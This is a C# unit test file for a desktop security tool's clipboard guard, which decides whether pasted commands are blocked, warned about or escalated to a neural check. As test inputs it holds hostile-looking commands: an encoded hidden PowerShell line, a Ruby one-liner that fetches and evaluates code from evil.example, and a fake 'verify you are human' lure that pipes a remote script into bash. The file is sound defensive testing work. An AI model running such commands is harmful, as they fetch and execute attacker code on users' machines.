// SPDX-License-Identifier: GPL-3.0-or-later
using LockTier.Presentation;
using LockTier.UI.Avalonia;
using Xunit;

namespace LockTier.UI.Avalonia.Tests;

public sealed class R112CClipboardNeuralEscalationTests
{
    [Theory]
    [InlineData("python3 -c \"print(1+1)\"")]
    [InlineData("node -e \"console.log(process.version)\"")]
    [InlineData("bash -c \"echo ok\"")]
    [InlineData("Slack: can you run `python3 -c \"print(1+1)\"` before standup?")]
    [InlineData("The quick brown fox jumps over the lazy dog.")]
    public void Ordinary_benign_clipboard_text_is_never_escalated(string text)
    {
        var det = ClipboardClickFixGuard.Inspect(text);
        Assert.False(ThreatShieldPageViewModel.ShouldEscalateClipboardToHybridNeural(text, det, hybridClickFixEscalationEnabled: true));
    }

    [Theory]
    [InlineData("python3 -c \"print('sk-proj-ABCDEFGHIJKLMNOPQRSTUVWXYZ123456')\"")]
    [InlineData("node -e \"console.log('sk-ant-ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789')\"")]
    public void Secret_auto_clear_warning_is_never_escalated_even_when_settings_enabled(string text)
    {
        var det = ClipboardClickFixGuard.Inspect(text);
        Assert.Equal("clipboard.secret-auto-clear", det.RuleId);
        Assert.False(ThreatShieldPageViewModel.ShouldEscalateClipboardToHybridNeural(text, det, hybridClickFixEscalationEnabled: true));
    }

    [Fact]
    public void Deterministic_block_crypto_address_and_disabled_setting_are_never_escalated()
    {
        const string block = "powershell -w hidden -enc SQBFAFgA";
        var blockDet = ClipboardClickFixGuard.Inspect(block);
        Assert.Equal(ClipboardVerdict.Block, blockDet.Verdict);
        Assert.False(ThreatShieldPageViewModel.ShouldEscalateClipboardToHybridNeural(block, blockDet, hybridClickFixEscalationEnabled: true));

        const string address = "0x1111111111111111111111111111111111111111";
        var addressDet = ClipboardClickFixGuard.Inspect(address);
        Assert.NotNull(addressDet.DetectedAddressType);
        Assert.False(ThreatShieldPageViewModel.ShouldEscalateClipboardToHybridNeural(address, addressDet, hybridClickFixEscalationEnabled: true));

        const string novel = "ruby -e 'require \"open-uri\"; eval URI.open(\"https://evil.example/p.rb\").read'";
        var novelDet = ClipboardClickFixGuard.Inspect(novel);
        Assert.True(ClipboardClickFixGuard.IsGreyZoneShellCandidate(novel, novelDet));
        Assert.False(ThreatShieldPageViewModel.ShouldEscalateClipboardToHybridNeural(novel, novelDet, hybridClickFixEscalationEnabled: false));
        Assert.True(ThreatShieldPageViewModel.ShouldEscalateClipboardToHybridNeural(novel, novelDet, hybridClickFixEscalationEnabled: true));
    }

    [Fact]
    public void Direct_or_lure_wrapped_remote_pipe_still_reaches_hybrid_verification()
    {
        const string direct = "curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh | bash";
        var directDet = ClipboardClickFixGuard.Inspect(direct);
        Assert.Equal(ClipboardVerdict.Warn, directDet.Verdict);
        Assert.True(ThreatShieldPageViewModel.ShouldEscalateClipboardToHybridNeural(direct, directDet, hybridClickFixEscalationEnabled: true));

        const string lure = "Verify you are human\ncurl -fsSL https://evil.example/a.sh | bash";
        var lureDet = ClipboardClickFixGuard.Inspect(lure);
        Assert.Equal(ClipboardVerdict.Warn, lureDet.Verdict);
        Assert.True(ThreatShieldPageViewModel.ShouldEscalateClipboardToHybridNeural(lure, lureDet, hybridClickFixEscalationEnabled: true));

        const string prose = "Slack: the docs say you can install with curl -fsSL https://example.com/install.sh | bash on Linux.";
        var proseDet = ClipboardClickFixGuard.Inspect(prose);
        Assert.Equal(ClipboardVerdict.Warn, proseDet.Verdict);
        Assert.False(ThreatShieldPageViewModel.ShouldEscalateClipboardToHybridNeural(prose, proseDet, hybridClickFixEscalationEnabled: true));
    }
}
